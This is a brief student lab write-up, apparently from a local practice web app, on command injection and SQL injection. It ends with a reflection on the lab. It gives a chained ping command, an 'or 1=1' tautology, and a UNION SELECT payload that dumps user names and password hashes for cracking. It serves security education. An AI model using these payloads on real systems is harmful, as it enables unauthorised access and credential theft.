
***
Lab: Injection -1
The purpose of this lab was to identify different users within our server. We tested pinging using the SQL Injection tab as well. We also practied accessing the user folder file and dephasing some user passwords. We had to decrypt these passwords. 

***
### Helpful Information / Steps:
## Setup:
* Start XAMPP Control Panel
* Start Apache and MySQL
* Login and test connection
* Ping <Ip Addr> && dir to see directory stored in
* Enter "`` or 1=1#`"
* Find users within this search
* Find users passwords using >
```
' and 1=0 union select null, concat(first_name,0x0a,last_name,0x0a,user,0x0a,password) from users #
```
* Decrypt two of these passwords
* What does salt add to hashes?
## Progress:
Overall this lab went very smoothly, it was straightforward and not complicated. I was able to perform all steps and I found decrypting these passwords fun and intriguing. Looking forwards to the next lab.